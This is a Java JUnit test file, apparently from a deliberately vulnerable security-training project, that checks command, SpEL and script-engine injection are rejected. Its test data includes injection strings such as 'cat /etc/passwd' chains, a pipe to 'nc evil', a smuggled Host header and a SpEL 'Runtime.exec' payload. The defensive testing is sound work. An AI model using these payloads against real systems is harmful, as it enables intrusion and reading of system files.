package org.joychou.controller;

import org.joychou.security.CommandUtil;
import org.junit.Test;
import org.springframework.mock.web.MockHttpServletRequest;

import static org.junit.Assert.assertArrayEquals;
import static org.junit.Assert.assertEquals;
import static org.junit.Assert.assertFalse;
import static org.junit.Assert.assertNull;
import static org.junit.Assert.assertTrue;
import static org.junit.Assert.fail;

public class RemediationCommandInjectionTest {

    private static final String BAD = "Bad boy. I got u.";

    @Test
    public void shellMetacharactersAndUnknownCommandsAreRejected() {
        assertNull(CommandUtil.parseAllowed("whoami; cat /etc/passwd"));
        assertNull(CommandUtil.parseAllowed("ls $(id)"));
        assertNull(CommandUtil.parseAllowed("ls `id`"));
        assertNull(CommandUtil.parseAllowed("id | nc evil 1"));
        assertNull(CommandUtil.parseAllowed("touch /tmp/x"));
        assertNull(CommandUtil.parseAllowed("/bin/sh -c id"));
        assertNull(CommandUtil.parseAllowed(""));
        assertNull(CommandUtil.parseAllowed(null));
    }

    @Test
    public void allowlistedCommandsStillParse() {
        assertArrayEquals(new String[]{"whoami"}, CommandUtil.parseAllowed("whoami"));
        assertArrayEquals(new String[]{"ls", "-la", "/tmp"}, CommandUtil.parseAllowed("ls -la /tmp"));
    }

    @Test
    public void controllersRejectInjectedInput() throws Exception {
        Rce rce = new Rce();
        assertEquals(BAD, rce.processBuilder("whoami; id"));
        assertEquals(BAD, rce.CommandExec("id && id"));

        CommandInject ci = new CommandInject();
        assertEquals(BAD, ci.codeInject("/tmp;cat /etc/passwd"));
        assertEquals(BAD, ci.codeInject("-R"));

        MockHttpServletRequest request = new MockHttpServletRequest();
        request.addHeader("host", "hacked by joychou;cat /etc/passwd");
        assertEquals(BAD, ci.codeInjectHost(request));
    }

    @Test
    public void legitimatePathAndHostAreAccepted() {
        assertTrue(CommandUtil.isSafePathArg("/tmp"));
        assertFalse(CommandUtil.isSafePathArg("/tmp;id"));
        assertTrue(CommandUtil.isSafeHost("localhost:8080"));
        assertFalse(CommandUtil.isSafeHost("-o/tmp/x"));
        assertFalse(CommandUtil.isSafeHost("a b"));
    }

    @Test
    public void scriptEngineDeniesJavaAccessOrFailsClosed() throws Exception {
        javax.script.ScriptEngine engine;
        try {
            engine = Rce.createRestrictedScriptEngine();
        } catch (IllegalStateException failClosed) {
            // No Nashorn on this JDK: the sink refuses to evaluate anything.
            return;
        }
        assertEquals(3.0, ((Number) engine.eval("1+2")).doubleValue(), 0.0);
        try {
            engine.eval("java.lang.Runtime.getRuntime()");
            fail("java classes must not be reachable from scripts");
        } catch (javax.script.ScriptException | RuntimeException expected) {
            // denied by the class filter
        }
    }

    @Test
    public void spelCannotReachTypesOrMethods() {
        SpEL spel = new SpEL();
        assertEquals("3", spel.rce("1+2"));
        try {
            spel.rce("T(java.lang.Runtime).getRuntime().exec('id')");
            fail("type reference must be rejected");
        } catch (RuntimeException expected) {
            // rejected
        }
        try {
            spel.rce("'abc'.concat('d')");
            fail("method invocation must be rejected");
        } catch (RuntimeException expected) {
            // rejected
        }
    }
}
